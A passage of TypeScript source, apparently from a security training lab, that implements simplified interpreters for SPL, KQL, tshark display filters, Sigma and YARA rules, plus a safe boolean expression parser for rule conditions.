    return Number.isNaN(n) ? String(cell) : n
  }
  const result = parseSum()
  if (pos !== tokens.length) return `Unsupported eval expression: "${expr}".`
  return typeof result === 'number' ? Math.round(result * 1000) / 1000 : result
}

function splStats(rows: LabRow[], stage: string): LabRow[] | string {
  const m = /^stats\s+(.+?)(?:\s+by\s+([\w.]+))?$/i.exec(stage)
  if (!m) return `Unsupported stats stage: "${stage}".`
  const byField = m[2]
  const aggSpecs = m[1].split(',').map((x) => x.trim()).filter(Boolean)
  const groups = new Map<string, LabRow[]>()
  for (const r of rows) {
    const key = byField ? String(r[byField] ?? '') : ''
    groups.set(key, [...(groups.get(key) ?? []), r])
  }
  if (!groups.size) groups.set('', [])
  const out: LabRow[] = []
  for (const [key, group] of groups) {
    const row: LabRow = byField ? { [byField]: key } : {}
    for (const spec of aggSpecs) {
      const am = /^(count|sum|avg|min|max|dc|distinct_count)(?:\(([\w.]+)\))?(?:\s+as\s+([\w.]+))?$/i.exec(spec)
      if (!am) return `Unsupported stats aggregation: "${spec}". Supported: count, sum(f), avg(f), min(f), max(f), dc(f), each optionally "as name".`
      const fn = am[1].toLowerCase()
      const field = am[2]
      const alias = am[3] ?? (fn === 'count' ? 'count' : `${fn}_${field ?? ''}`)
      if (fn === 'count') { row[alias] = group.length; continue }
      if (!field) return `stats ${fn} needs a field, e.g. ${fn}(bytes_out).`
      if (fn === 'dc' || fn === 'distinct_count') {
        row[alias] = new Set(group.map((r) => String(r[field] ?? ''))).size
        continue
      }
      const nums = group.map((r) => Number(r[field])).filter((n) => !Number.isNaN(n))
      row[alias] = !nums.length ? 0
        : fn === 'sum' ? nums.reduce((a, b) => a + b, 0)
        : fn === 'avg' ? Math.round((nums.reduce((a, b) => a + b, 0) / nums.length) * 100) / 100
        : fn === 'min' ? Math.min(...nums)
        : Math.max(...nums)
    }
    out.push(row)
  }
  return out
}

export function runSpl(query: string, dataset: LabDataset): RunResult {
  const q = query.trim()
  if (!q) return fail(`Empty search. Start with index=${dataset.id}.`)
  const parts = splitPipeline(q)
  let rows = [...dataset.rows]
  const head = parts[0].replace(/^search\s+/i, '')
  const terms = head.match(/(?:[^\s"]+|"[^"]*")+/g) ?? []
  let negateNext = false
  for (const term of terms) {
    if (/^NOT$/i.test(term)) { negateNext = true; continue }
    if (/^AND$/i.test(term)) continue
    if (/^OR$/i.test(term)) return fail('OR in the search head is not supported in this subset — use | where a=1 OR b=2 after the head.')
    const filtered = splTermFilter(rows, term, dataset)
    if (typeof filtered === 'string') return fail(filtered)
    if (negateNext) {
      const keep = new Set(filtered)
      rows = rows.filter((r) => !keep.has(r))
      negateNext = false
    } else rows = filtered
  }
  for (const stage of parts.slice(1)) {
    const s = stage.trim()
    let m: RegExpExecArray | null
    if (/^stats\s+/i.test(s)) {
      const r = splStats(rows, s)
      if (typeof r === 'string') return fail(r)
      rows = r
    } else if ((m = /^where\s+(.+)$/i.exec(s))) {
      const r = splWhere(rows, m[1])
      if (typeof r === 'string') return fail(r)
      rows = r
    } else if ((m = /^search\s+(.+)$/i.exec(s))) {
      for (const term of m[1].match(/(?:[^\s"]+|"[^"]*")+/g) ?? []) {
        const filtered = splTermFilter(rows, term, dataset)
        if (typeof filtered === 'string') return fail(filtered)
        rows = filtered
      }
    } else if ((m = /^eval\s+([\w.]+)\s*=\s*(.+)$/i.exec(s))) {
      const [, col, expr] = m
      const next: LabRow[] = []
      for (const r of rows) {
        const v = splEvalExpr(r, expr)
        if (typeof v === 'string' && /Unsupported|must be|division|not in|Missing|Unexpected/.test(v) && !/^["']/.test(expr.trim())) return fail(v)
        next.push({ ...r, [col]: v })
      }
      rows = next
    } else if ((m = /^fields\s+(-)?\s*(.+)$/i.exec(s))) {
      const cols = m[2].split(/[,\s]+/).map((c) => c.trim()).filter(Boolean)
      rows = m[1]
        ? rows.map((r) => Object.fromEntries(Object.entries(r).filter(([k]) => !cols.includes(k))))
        : rows.map((r) => Object.fromEntries(cols.map((c) => [c, r[c] ?? ''])))
    } else if ((m = /^sort\s+(-|\+)?\s*([\w.]+)$/i.exec(s))) {
      const dir = m[1] === '-' ? -1 : 1
      const f = m[2]
      rows = [...rows].sort((a, b) => dir * (Number(a[f]) - Number(b[f]) || String(a[f]).localeCompare(String(b[f]))))
    } else if ((m = /^head\s+(\d+)$/i.exec(s))) rows = rows.slice(0, Number(m[1]))
    else if ((m = /^tail\s+(\d+)$/i.exec(s))) {
      const n = Number(m[1])
      rows = n <= 0 ? [] : rows.slice(-n)
    } else if ((m = /^top\s+(?:limit=)?(\d+)\s+([\w.]+)$/i.exec(s))) {
      const n = Number(m[1])
      const f = m[2]
      const total = Math.max(1, rows.length)
      rows = statsBy(rows, f)
        .sort((a, b) => Number(b.count) - Number(a.count))
        .slice(0, Math.max(0, n))
        .map((r) => ({ [f]: r[f], count: r.count, percent: Number(((Number(r.count) / total) * 100).toFixed(1)) }))
    } else if ((m = /^rename\s+([\w.]+)\s+as\s+([\w.]+)$/i.exec(s))) {
      const [, from, to] = m
      rows = rows.map((r) => {
        const next: LabRow = {}
        for (const [k, v] of Object.entries(r)) next[k === from ? to : k] = v
        return next
      })
    } else if ((m = /^dedup\s+([\w.]+)$/i.exec(s))) {
      const seen = new Set<string>()
      rows = rows.filter((r) => { const k = String(r[m![1]] ?? ''); if (seen.has(k)) return false; seen.add(k); return true })
    } else if ((m = /^table\s+(.+)$/i.exec(s))) {
      const cols = m[1].split(/[,\s]+/).map((c) => c.trim()).filter(Boolean)
      rows = rows.map((r) => Object.fromEntries(cols.map((c) => [c, r[c] ?? ''])))
    } else return fail(`Unsupported SPL stage: "${s}". Supported: stats count/sum/avg/min/max/dc [by], top, where (AND/OR), search, eval, fields, sort, head, tail, dedup, rename, table.`)
  }
  return ok(rows)
}

// ------------------------------------------------------------------
// KQL subset — real KQL string semantics: == / != are
// case-SENSITIVE, =~ / !~ insensitive; contains/startswith/
// endswith/has are insensitive, *_cs forms sensitive. Table
// names are case-sensitive too, as in Sentinel/Defender.
// ------------------------------------------------------------------

function kqlWhere(rows: LabRow[], expr: string): LabRow[] | string {
  // Strip outer balanced parens recursively and evaluate simple parenthesized groups
  const stripOuter = (s: string): string => {
    let t = s.trim()
    while (t.startsWith('(') && t.endsWith(')')) {
      let depth = 0
      let wrapsAll = true
      for (let i = 0; i < t.length; i++) {
        if (t[i] === '(') depth++
        else if (t[i] === ')') depth--
        if (depth === 0 && i < t.length - 1) { wrapsAll = false; break }
      }
      if (!wrapsAll) break
      t = t.slice(1, -1).trim()
    }
    return t
  }
  const splitTopLevel = (s: string, kw: 'or' | 'and'): string[] => {
    const out: string[] = []
    let depth = 0, quote: string | null = null, start = 0
    const re = kw === 'or' ? /^\s+or\s+/i : /^\s+and\s+/i
    for (let i = 0; i < s.length; i++) {
      const ch = s[i]!
      if (quote) { if (ch === quote && s[i - 1] !== '\\') quote = null; continue }
      if (ch === '"' || ch === "'") { quote = ch; continue }
      if (ch === '(') { depth++; continue }
      if (ch === ')') { depth = Math.max(0, depth - 1); continue }
      if (depth === 0) {
        const m = re.exec(s.slice(i))
        if (m) {
          out.push(s.slice(start, i).trim())
          i += m[0].length - 1
          start = i + 1
        }
      }
    }
    out.push(s.slice(start).trim())
    return out.filter(Boolean)
  }
  const testOne = (r: LabRow, rawCond: string): boolean | string => {
    const cond = stripOuter(rawCond)
    if (splitTopLevel(cond, 'or').length > 1 || splitTopLevel(cond, 'and').length > 1) {
      return testExpr(r, cond)
    }
    const inM = /^([\w.]+)\s+(!?in~?)\s*\(([^)]+)\)$/i.exec(cond)
    if (inM) {
      const op = inM[2]!.toLowerCase()
      const negate = op.startsWith('!')
      const insensitive = op.endsWith('~')
      const items = inM[3]!.split(',').map((x) => stripQuotes(x.trim()))
      const val = String(r[inM[1]!] ?? '')
      const hit = items.some((it) => insensitive ? val.toLowerCase() === it.toLowerCase() : val === it)
      return negate ? !hit : hit
    }
    const m = /^([\w.]+)\s*(==|!=|=~|!~|>=|<=|>|<|contains_cs|startswith_cs|endswith_cs|contains|startswith|endswith|has_cs|has)\s*(.+)$/i.exec(cond)
    if (!m) return `Unsupported where condition: "${cond}". Use Field == "value" (case-sensitive), =~ (insensitive), in ("a","b"), contains, startswith, endswith, >, <.`
    const rawOp = m[2].toLowerCase()
    const sensitive = rawOp === '==' || rawOp === '!=' || rawOp.endsWith('_cs')
    const op = rawOp === '=~' ? '==' : rawOp === '!~' ? '!=' : rawOp.replace(/_cs$/, '') === 'has' ? 'contains' : rawOp.replace(/_cs$/, '')
    return compare(r[m[1]], op, m[3], sensitive)
  }
  const testExpr = (r: LabRow, rawExpr: string): boolean | string => {
    const cleaned = stripOuter(rawExpr)
    const orGroups = splitTopLevel(cleaned, 'or')
    for (const group of orGroups) {
      let groupOk = true
      for (const cond of splitTopLevel(group, 'and')) {
        const v = testOne(r, cond)
        if (typeof v === 'string') return v
        if (!v) groupOk = false
      }
      if (groupOk) return true
    }
    return false
  }
  const out: LabRow[] = []
  for (const r of rows) {
    const v = testExpr(r, expr)
    if (typeof v === 'string') return v
    if (v) out.push(r)
  }
  return out
}

export function runKql(query: string, dataset: LabDataset): RunResult {
  const q = query.trim()
  if (!q) return fail(`Empty query. Start with ${dataset.table}.`)
  const parts = splitPipeline(q)
  const acceptedTables = [dataset.table, ...(dataset.aliases ?? [])]
  if (!acceptedTables.includes(parts[0])) {
    const aliasNote = dataset.aliases?.length ? ` (legacy alias ${dataset.aliases.join(', ')} also accepted)` : ''
    return fail(`Table "${parts[0]}" is not in this lab VM. This dataset is ${dataset.table}${aliasNote}. KQL table names are case-sensitive.${dataset.schemaNote ? ` ${dataset.schemaNote}` : ''}`)
  }
  let rows = [...dataset.rows]
  for (const stage of parts.slice(1)) {
    const s = stage.trim()
    let m: RegExpExecArray | null
    if (/^where\s+/i.test(s)) {
      const r = kqlWhere(rows, s.replace(/^where\s+/i, ''))
      if (typeof r === 'string') return fail(r)
      rows = r
    } else if ((m = /^summarize\s+(?:([\w.]+)\s*=\s*)?dcount\(([\w.]+)\)(?:\s+by\s+([\w.]+))?$/i.exec(s))) {
      const alias = m[1] ?? `dcount_${m[2]}`
      const target = m[2]!
      const groupField = m[3]
      if (!groupField) {
        const distinct = new Set(rows.map((r) => String(r[target] ?? '')))
        rows = [{ [alias]: distinct.size }]
      } else {
        const groups = new Map<string, Set<string>>()
        for (const r of rows) {
          const gk = String(r[groupField] ?? '')
          let set = groups.get(gk)
          if (!set) { set = new Set(); groups.set(gk, set) }
          set.add(String(r[target] ?? ''))
        }
        rows = [...groups.entries()].map(([k, set]) => ({ [groupField]: k, [alias]: set.size }))
          .sort((a, b) => Number(b[alias]) - Number(a[alias]))
      }
    } else if ((m = /^summarize\s+(?:([\w.]+)\s*=\s*)?count\(\)(?:\s+by\s+([\w.]+))?$/i.exec(s))) {
      const alias = m[1] ?? 'count_'
      const field = m[2]
      rows = field
        ? statsBy(rows, field).map((r) => ({ [field]: r[field], [alias]: r.count }))
        : [{ [alias]: rows.length }]
    } else if ((m = /^(?:sort|order)\s+by\s+([\w.]+)(\s+(desc|asc))?$/i.exec(s))) {
      const dir = (m[3] ?? 'desc').toLowerCase() === 'desc' ? -1 : 1
      const f = m[1]
      rows = [...rows].sort((a, b) => dir * (Number(a[f]) - Number(b[f]) || String(a[f]).localeCompare(String(b[f]))))
    } else if ((m = /^top\s+(\d+)\s+by\s+([\w.]+)(\s+(desc|asc))?$/i.exec(s))) {
      const n = Number(m[1])
      const f = m[2]
      const dir = (m[4] ?? 'desc').toLowerCase() === 'desc' ? -1 : 1
      rows = [...rows]
        .sort((a, b) => dir * (Number(a[f]) - Number(b[f]) || String(a[f]).localeCompare(String(b[f]))))
        .slice(0, Math.max(0, n))
    } else if ((m = /^(take|limit)\s+(\d+)$/i.exec(s))) rows = rows.slice(0, Number(m[2]))
    else if ((m = /^extend\s+([\w.]+)\s*=\s*(.+)$/i.exec(s))) {
      const col = m[1]
      const rawExpr = m[2].trim()
      const isQuoted = /^["'].*["']$/.test(rawExpr)
      const isNum = /^-?\d+(?:\.\d+)?$/.test(rawExpr)
      rows = rows.map((r) => ({
        ...r,
        [col]: isQuoted ? stripQuotes(rawExpr) : isNum ? Number(rawExpr) : (r[rawExpr] ?? rawExpr),
      }))
    } else if ((m = /^project\s+(.+)$/i.exec(s))) {
      const cols = m[1].split(',').map((c) => c.trim()).filter(Boolean)
      rows = rows.map((r) => Object.fromEntries(cols.map((c) => [c, r[c] ?? ''])))
    } else if ((m = /^distinct\s+([\w.]+)$/i.exec(s))) {
      const seen = new Set<string>()
      rows = rows.filter((r) => { const k = String(r[m![1]] ?? ''); if (seen.has(k)) return false; seen.add(k); return true })
        .map((r) => ({ [m![1]]: r[m![1]] }))
    } else if (/^count$/i.test(s)) rows = [{ Count: rows.length }]
    else return fail(`Unsupported KQL operator: "${s}". Supported: where (incl. in, parens), summarize [alias=]count()|dcount() [by], sort/order by, top N by, take/limit, extend, project, distinct, count.`)
  }
  return ok(rows)
}

// ------------------------------------------------------------------
// tshark / Wireshark display-filter subset
// ------------------------------------------------------------------

export function runTshark(filter: string, dataset: LabDataset): RunResult {
  const f = filter.trim()
  if (!f) return fail('Empty display filter. Example shape: dns.qry.name contains "example"')
  const tokens = f.match(/\(|\)|&&|\|\||!|"(?:[^"]*)"|[^\s()]+/g) ?? []
  let pos = 0
  const peek = () => tokens[pos]
  function parseExpr(row: LabRow): boolean {
    let v = parseTerm(row)
    while (peek() === '||') { pos++; const r = parseTerm(row); v = v || r }
    return v
  }
  function parseTerm(row: LabRow): boolean {
    let v = parseFactor(row)
    while (peek() === '&&') { pos++; const r = parseFactor(row); v = v && r }
    return v
  }
  function parseFactor(row: LabRow): boolean {
    if (peek() === '!') { pos++; return !parseFactor(row) }
    if (peek() === '(') { pos++; const v = parseExpr(row); if (peek() === ')') pos++; return v }
    const field = tokens[pos++]
    if (!field) throw new Error('Unexpected end of filter.')
    const op = tokens[pos++]
    if (!op || !['==', '!=', '>', '<', '>=', '<=', 'contains'].includes(op)) {
      throw new Error(`Expected an operator after "${field}" (==, !=, >, <, contains).`)
    }
    const value = tokens[pos++]
    if (value === undefined) throw new Error(`Missing value after "${field} ${op}".`)
    if (field === 'ip.addr') return compare(row['ip.src'], op, value, true) || compare(row['ip.dst'], op, value, true)
    if (field === 'tcp.port' || field === 'udp.port') return compare(row[field], op, value)
    return compare(row[field], op, value, op === '==' || op === '!=')
  }
  try {
    const rows = dataset.rows.filter((row) => { pos = 0; return parseExpr(row) })
    return ok(rows, 'packets')
  } catch (e) {
    return fail(e instanceof Error ? e.message : 'Could not parse display filter.')
  }
}

// ------------------------------------------------------------------
// CSP-safe boolean expression evaluator (Sigma/YARA conditions).
// The site CSP has no 'unsafe-eval', so conditions must never be
// compiled with the Function constructor or eval — in the browser
// that throws / silently matches nothing while server grading
// passes, so Run and Submit contradict each other. This small
// recursive-descent parser covers exactly the substituted
// condition grammar: true/false, numbers, && || ! (and/or/not),
// parentheses, and == != >= <= > < comparisons (filesize).
// Anything outside that grammar throws; callers turn that into a
// clean no-match (Sigma) or a visible error (YARA).
// ------------------------------------------------------------------

export function evaluateBooleanExpression(expr: string): boolean {
  type Value = boolean | number
  type Tok = { kind: 'value'; value: Value } | { kind: 'op'; value: string }
  const tokens: Tok[] = []
  const tokenRe = /\s*(?:(&&|\|\||==|!=|>=|<=|>|<|=|!|\(|\))|(true|false|and|or|not)\b|(-?\d+(?:\.\d+)?))/gy
  let consumed = 0
  let m: RegExpExecArray | null
  while ((m = tokenRe.exec(expr)) !== null) {
    if (m.index !== consumed) throw new Error(`Unsupported condition near "${expr.slice(consumed, consumed + 16)}".`)
    consumed = tokenRe.lastIndex
    if (m[1]) tokens.push({ kind: 'op', value: m[1] === '=' ? '==' : m[1] })
    else if (m[2]) {
      const word = m[2].toLowerCase()
      if (word === 'true' || word === 'false') tokens.push({ kind: 'value', value: word === 'true' })
      else tokens.push({ kind: 'op', value: word === 'and' ? '&&' : word === 'or' ? '||' : '!' })
    } else tokens.push({ kind: 'value', value: Number(m[3]) })
  }
  if (expr.slice(consumed).trim()) throw new Error(`Unsupported condition near "${expr.slice(consumed).trim().slice(0, 16)}".`)
  if (!tokens.length) throw new Error('Empty condition.')

  let pos = 0
  const peekOp = (...ops: string[]) => {
    const t = tokens[pos]
    return t?.kind === 'op' && ops.includes(t.value) ? t.value : null
  }
  function parseOr(): Value {
    let left = parseAnd()
    while (peekOp('||')) { pos++; const right = parseAnd(); left = Boolean(left) || Boolean(right) }
    return left
  }
  function parseAnd(): Value {
    let left = parseUnary()
    while (peekOp('&&')) { pos++; const right = parseUnary(); left = Boolean(left) && Boolean(right) }
    return left
  }
  function parseUnary(): Value {
    if (peekOp('!')) { pos++; return !parseUnary() }
    return parseComparison()
  }
  function parseComparison(): Value {
    const left = parsePrimary()
    const op = peekOp('==', '!=', '>=', '<=', '>', '<')
    if (!op) return left
    pos++
    const right = parsePrimary()
    if (op === '==' || op === '!=') {
      if (typeof left !== typeof right) throw new Error('Cannot compare a boolean with a number in a condition.')
      return op === '==' ? left === right : left !== right
    }
    if (typeof left !== 'number' || typeof right !== 'number') throw new Error('Relational comparisons need numbers on both sides.')
    switch (op) {
      case '>=': return left >= right
      case '<=': return left <= right
      case '>': return left > right
      default: return left < right
    }
  }
  function parsePrimary(): Value {
    const t = tokens[pos]
    if (!t) throw new Error('Unexpected end of condition.')
    if (t.kind === 'op' && t.value === '(') {
      pos++
      const v = parseOr()
      if (!peekOp(')')) throw new Error('Missing closing parenthesis in condition.')
      pos++
      return v
    }
    if (t.kind === 'value') { pos++; return t.value }
    throw new Error(`Unexpected "${t.value}" in condition.`)
  }
  const result = parseOr()
  if (pos !== tokens.length) throw new Error('Trailing tokens in condition.')
  return Boolean(result)
}

// ------------------------------------------------------------------
// Sigma subset
// ------------------------------------------------------------------

interface SigmaRule {
  title: string
  logsource?: { product?: string; category?: string; service?: string }
  selections: Record<string, Array<[string, string, string[]]>>
  condition: string
}

export function parseSigma(text: string): SigmaRule | string {
  const title = /^title:\s*(.+)$/m.exec(text)?.[1]?.trim() ?? ''
  if (!title) return 'Sigma rule needs a title: line.'
  if (!/^detection:/m.test(text)) return 'Sigma rule needs a detection: block.'
  const condition = /^\s*condition:\s*(.+)$/m.exec(text)?.[1]?.trim() ?? ''
  if (!condition) return 'Sigma detection needs a condition: line.'
  const logBlock = /^logsource:\s*\n((?:[ \t]+.+\n?)*)/m.exec(text)?.[1] ?? ''
  const logsource = logBlock ? {
    product: /^\s*product:\s*(.+)$/m.exec(logBlock)?.[1]?.trim(),
    category: /^\s*category:\s*(.+)$/m.exec(logBlock)?.[1]?.trim(),
    service: /^\s*service:\s*(.+)$/m.exec(logBlock)?.[1]?.trim(),
  } : undefined

  // Indentation-agnostic YAML subset: standard Sigma uses 2-space
  // steps (detection: / selection: / Field|contains:), older lab
  // starters use 4-space steps. Track the detection block by
  // relative indent instead of demanding one exact width: a
  // selection is a bare "name:" one level under detection:, its
  // fields are "Field|modifier: value" deeper than that, and list
  // values are "- item" deeper than their field.
  const selections: SigmaRule['selections'] = {}
  let inDetection = false
  let detectionIndent = 0
  let selectionIndent: number | null = null
  let current: string | null = null
  let pending: [string, string] | null = null
  const TOP_LEVEL = /^(title|id|status|description|author|date|logsource|detection|level|tags|references|falsepositives)$/
  for (const rawLine of text.split('\n')) {
    const line = rawLine.replace(/\t/g, '  ')
    if (!line.trim() || line.trim().startsWith('#')) continue
    const indent = line.length - line.trimStart().length
    const body = line.trim()
    if (indent === 0) {
      inDetection = /^detection:\s*$/.test(body)
      detectionIndent = 0
      selectionIndent = null
      current = null
      pending = null
      continue
    }
    if (!inDetection) continue
    if (/^condition:/.test(body)) { current = null; pending = null; continue }
    const bare = /^(\w+):\s*$/.exec(body)
    if (bare && !TOP_LEVEL.test(bare[1]) && (selectionIndent === null || indent <= selectionIndent)) {
      selectionIndent = indent
      current = bare[1]
      selections[current] = selections[current] ?? []
      pending = null
      continue
    }
    if (!current || selectionIndent === null || indent <= selectionIndent) continue
    const item = /^-\s*(.+)$/.exec(body)
    if (item && pending) {
      const entry = selections[current].find(([f, op]) => f === pending![0] && op === pending![1])
      if (entry) entry[2].push(stripQuotes(item[1].trim()))
      continue
    }
    const kv = /^([\w.]+(?:\|[\w]+)*):\s*(.*)$/.exec(body)
    if (!kv) continue
    const [field, ...modifiers] = kv[1].split('|')
    const mods = modifiers.map((x) => x.toLowerCase())
    const unsupported = mods.filter((x) => !['contains', 'endswith', 'startswith', 'all'].includes(x))
    if (unsupported.length) {
      return `Unsupported Sigma modifier "|${unsupported[0]}" on ${field}. Supported here: |contains, |endswith, |startswith, |all.`
    }
    const baseOp = mods.includes('contains') ? 'contains'
      : mods.includes('endswith') ? 'endswith'
      : mods.includes('startswith') ? 'startswith' : '=='
    const op = mods.includes('all') ? `${baseOp}-all` : baseOp
    pending = [field, op]
    const rawValue = kv[2].trim()
    let values: string[] = []
    if (rawValue.startsWith('[') && rawValue.endsWith(']')) {
      values = rawValue.slice(1, -1).split(',').map((v) => stripQuotes(v.trim())).filter(Boolean)
    } else if (rawValue) values = [stripQuotes(rawValue)]
    selections[current].push([field, op, values])
  }
  const names = Object.keys(selections).filter((n) => selections[n].some(([, , v]) => v.length > 0))
  if (!names.length) {
    return 'No selection fields found. Use standard Sigma YAML: detection: then an indented selection: then indented Field|contains: value lines.'
  }
  for (const n of Object.keys(selections)) {
    selections[n] = selections[n].filter(([, , v]) => v.length > 0)
    if (!selections[n].length) delete selections[n]
  }
  return { title, ...(logsource ? { logsource } : {}), selections, condition }
}

/** Sigma taxonomy field -> row field, per dataset schema. Sigma
 *  Image/ParentImage/CommandLine are taxonomy names; the Defender
 *  DeviceProcessEvents dataset stores them as FolderPath /
 *  InitiatingProcessFolderPath / ProcessCommandLine. */
const SIGMA_FIELD_ALIASES: Record<string, string[]> = {
  Image: ['Image', 'FolderPath'],
  ParentImage: ['ParentImage', 'InitiatingProcessFolderPath'],
  CommandLine: ['CommandLine', 'ProcessCommandLine'],
  ParentCommandLine: ['ParentCommandLine', 'InitiatingProcessCommandLine'],
  User: ['User', 'AccountName', 'Account', 'user'],
  Computer: ['Computer', 'DeviceName', 'host'],
  Host: ['Host', 'DeviceName', 'host', 'Computer'],
  DestinationIp: ['DestinationIp', 'RemoteIP', 'dst_ip', 'dest_ip'],
  DestinationPort: ['DestinationPort', 'RemotePort', 'dst_port', 'dest_port'],
  TargetFilename: ['TargetFilename', 'FolderPath'],
  OriginalFileName: ['OriginalFileName', 'FileName'],
}

function sigmaCell(row: LabRow, field: string): string | number | undefined {
  if (row[field] !== undefined) return row[field]
  for (const alias of SIGMA_FIELD_ALIASES[field] ?? []) {
    if (row[alias] !== undefined) return row[alias]
  }
  return undefined
}

export function runSigma(text: string, dataset: LabDataset): RunResult {
  const rule = parseSigma(text)
  if (typeof rule === 'string') return fail(rule)
  const matchesSelection = (row: LabRow, name: string) => {
    const entry = Object.entries(rule.selections).find(([k]) => k.toLowerCase() === name.toLowerCase())
    if (!entry) return false
    return entry[1].every(([field, op, values]) => {
      const cell = sigmaCell(row, field)
      if (op.endsWith('-all')) {
        const base = op.slice(0, -4)
        return values.every((v) => compare(cell, base, v))
      }
      return values.some((v) => compare(cell, op, v))
    })
  }
  const selNames = Object.keys(rule.selections)
  const condRaw = rule.condition.trim()
  const rows = dataset.rows.filter((row) => {
    let expr = condRaw
    expr = expr.replace(/\b(1|all|any)\s+of\s+([a-z0-9_]+)\*/gi, (_, q: string, prefix: string) => {
      const group = selNames.filter((n) => n.toLowerCase().startsWith(prefix.toLowerCase()))
      if (!group.length) return 'false'
      const matched = group.filter((n) => matchesSelection(row, n)).length
      return String(q.toLowerCase() === 'all' ? matched === group.length : matched >= 1)
    })
    expr = expr.replace(/\b([a-zA-Z_]\w*)\b/g, (tok) => {
      const low = tok.toLowerCase()
      if (low === 'and') return '&&'
      if (low === 'or') return '||'
      if (low === 'not') return '!'
      if (low === 'true' || low === 'false') return low
      return String(matchesSelection(row, tok))
    })
    if (!/^[truefals\s&|!()]+$/.test(expr)) return false
    try {
      return evaluateBooleanExpression(expr)
    } catch {
      return false
    }
  })
  const r = ok(rows, 'matching events')
  r.summary = `Rule "${rule.title}" matched ${rows.length} events`
  return r
}

/** Real Sigma -> Splunk SPL / Microsoft Sentinel KQL transpiler. */
export function convertSigmaToQuery(
  text: string,
  target: 'spl' | 'kql',
): { ok: true; query: string; target: 'spl' | 'kql' } | { ok: false; error: string } {
  const rule = parseSigma(text)
  if (typeof rule === 'string') return { ok: false, error: rule }
  return transpileSigma(rule, target)
}

// ------------------------------------------------------------------
// YARA subset (wildcards ??, nocase/wide/ascii, filesize, uint16 PE, N of ($p*))
// ------------------------------------------------------------------

function matchHexWithWildcards(haystackHex: string, patternHex: string): boolean {
  const clean = patternHex.replace(/\s+/g, '').toLowerCase()
  if (!clean || clean.length % 2 !== 0) return false
  if (!clean.includes('?')) return haystackHex.includes(clean)
  const regexStr = clean.replace(/\?\?/g, '[0-9a-f]{2}').replace(/\?/g, '[0-9a-f]')
  try {
    return new RegExp(regexStr).test(haystackHex)
  } catch {
    return false
  }
}

export function runYara(text: string, dataset: LabDataset): RunResult {
  const name = /rule\s+(\w+)/.exec(text)?.[1]
  if (!name) return fail('YARA rule needs: rule RuleName { ... }')
  const stringsBlock = /strings:([\s\S]*?)condition:/.exec(text)?.[1] ?? ''
  const condition = /condition:([\s\S]*?)\}/.exec(text)?.[1]?.trim() ?? ''
  if (!condition) return fail('YARA rule needs a condition: section.')
  const defs = new Map<string, { value: string; nocase: boolean; wide: boolean; ascii: boolean; hex: boolean }>()
  for (const m of stringsBlock.matchAll(/\$(\w+)\s*=\s*(?:"([^"]*)"((?:\s+(?:nocase|wide|ascii))*)|\{([^}]*)\})/g)) {
    if (m[4] !== undefined) {
      defs.set(m[1], { value: m[4].replace(/\s+/g, ''), nocase: false, wide: false, ascii: false, hex: true })
    } else {
      const mods = (m[3] ?? '').toLowerCase()
      defs.set(m[1], { value: m[2], nocase: mods.includes('nocase'), wide: mods.includes('wide'), ascii: mods.includes('ascii'), hex: false })
    }
  }
  if (!defs.size) return fail('No $strings defined. Add at least one $a = "text" string.')
  const hexOf = (s: string) => [...s].map((c) => c.charCodeAt(0).toString(16).padStart(2, '0')).join('')
  const rows: LabRow[] = []
  for (const file of dataset.rows) {
    const content = String(file.content ?? '')
    const contentHex = hexOf(content)
    const fSize = Number(file.size ?? content.length)
    const hit = new Map<string, boolean>()
    for (const [id, def] of defs) {
      if (def.hex) {
        hit.set(id, matchHexWithWildcards(contentHex, def.value))
      } else {
        // Real YARA semantics: default = ascii bytes; wide =
        // UTF-16LE (each char followed by a NUL byte); ascii+wide
        // = either encoding; wide alone does NOT match plain
        // ascii text. nocase folds case in either encoding.
        const fold = (x: string) => (def.nocase ? x.toLowerCase() : x)
        const hay = fold(content)
        const asciiMatch = hay.includes(fold(def.value))
        const wideNeedle = fold([...def.value].map((c) => `${c}\u0000`).join(''))
        const wideMatch = hay.includes(wideNeedle)
        hit.set(id, def.wide && def.ascii ? asciiMatch || wideMatch
          : def.wide ? wideMatch
          : asciiMatch)
      }
    }
    const hits = [...hit.values()].filter(Boolean).length
    let matched: boolean
    const ofThem = /^(any|all|\d+)\s+of\s+them$/i.exec(condition)
    if (ofThem) {
      matched = ofThem[1].toLowerCase() === 'any' ? hits >= 1
        : ofThem[1].toLowerCase() === 'all' ? hits === defs.size
        : hits >= Number(ofThem[1])
    } else {
      let expr = condition
      // Support N/any/all of ($prefix*)
      expr = expr.replace(/\b(any|all|\d+)\s+of\s+\(\$(\w+)\*\)/gi, (_, q: string, prefix: string) => {
        const group = [...hit.entries()].filter(([k]) => k.startsWith(prefix))
        const gh = group.filter(([, v]) => v).length
        const okGroup = q.toLowerCase() === 'any' ? gh >= 1
          : q.toLowerCase() === 'all' ? group.length > 0 && gh === group.length
          : gh >= Number(q)
        return String(okGroup)
      })
      // Support any/all/N of them inside compound conditions
      expr = expr.replace(/\b(any|all|\d+)\s+of\s+them\b/gi, (_, q: string) => {
        const okThem = q.toLowerCase() === 'any' ? hits >= 1
          : q.toLowerCase() === 'all' ? hits === defs.size
          : hits >= Number(q)
        return String(okThem)
      })
      // Support uint16(0) == 0x5A4D PE magic check
      expr = expr.replace(/uint16\(0\)\s*==\s*0x5a4d/gi, () => String(content.startsWith('MZ')))
      expr = expr.replace(/uint16\(0\)\s*==\s*0x4d5a/gi, () => String(content.startsWith('ZM')))
      // Support filesize comparisons
      expr = expr.replace(/\bfilesize\b/gi, String(fSize))
      expr = expr.replace(/\$(\w+)/g, (_, id: string) => String(hit.get(id) ?? false))
        .replace(/\band\b/gi, '&&').replace(/\bor\b/gi, '||').replace(/\bnot\b/gi, '!')
      if (!/^[truefals\d\s&|!()<>=-]+$/.test(expr)) return fail(`Unsupported YARA condition: "${condition}". Use any/all/N of them, $a and $b, uint16(0) == 0x5A4D, or filesize < N.`)
      try {
        matched = evaluateBooleanExpression(expr)
      } catch {
        return fail(`Unsupported YARA condition: "${condition}". Use any/all/N of them, $a and $b, uint16(0) == 0x5A4D, or filesize < N.`)
      }
    }
    if (matched) rows.push({ rule: name, file: file.name, size: fSize, strings_matched: [...hit.entries()].filter(([, v]) => v).map(([k]) => `$${k}`).join(' ') })
  }
  const r = ok(rows, 'matching files')
  r.summary = `Rule ${name} matched ${rows.length} files`
  return r
}

// ------------------------------------------------------------------
// Virtual filesystem + shell
// ------------------------------------------------------------------

export interface VmFile { path: string; content: string }
export interface VmState { cwd: string; history: string[] }

export const VM_FILES: VmFile[] = [
